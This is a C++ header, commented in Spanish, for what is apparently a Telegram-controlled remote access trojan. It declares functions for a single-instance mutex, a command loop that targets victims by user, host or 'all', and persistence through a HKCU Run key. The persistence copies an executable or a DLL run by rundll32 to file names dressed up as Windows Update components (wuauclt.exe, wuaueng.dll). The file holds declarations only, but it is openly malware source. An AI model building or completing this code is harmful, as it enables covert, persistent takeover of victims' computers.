#pragma once
#include <string>
#include <windows.h>

// Agente residente Telegram: loop getUpdates con comandos por objetivo.
// IDs: user, host o user@host (case-insensitive), mas "all" para broadcast.

// Si ya hay una instancia residente, devuelve false (el llamador debe salir).
bool ClaimRatInstance();
// Libera el mutex de instancia (usado por /update antes de relanzar).
void ReleaseRatInstance();
// Copia el exe a %APPDATA% + Run key HKCU (best effort, sin crash).
void InstallRatPersistence();
// Ruta de la copia persistente (%APPDATA%\Microsoft\Windows\Update\wuauclt.exe).
std::string RatPersistPath();
// --- Modo DLL (spark.dll): el worker avisa que corre dentro de una DLL ---
// Guarda el HMODULE propio; RatIsDll() es true solo en el worker-DLL.
void SetRatDllMode(HMODULE mod);
bool RatIsDll();
HMODULE RatSelfModule();
// Ruta de la copia DLL persistente (...\\Update\\wuaueng.dll).
std::string RatDllPersistPath();
// Persistencia DLL: copia la dll + Run key HKCU con rundll32.
void InstallRatDllPersistence();
// Bucle infinito de comandos. No retorna.
void RunRat(const std::string& user, const std::string& host);
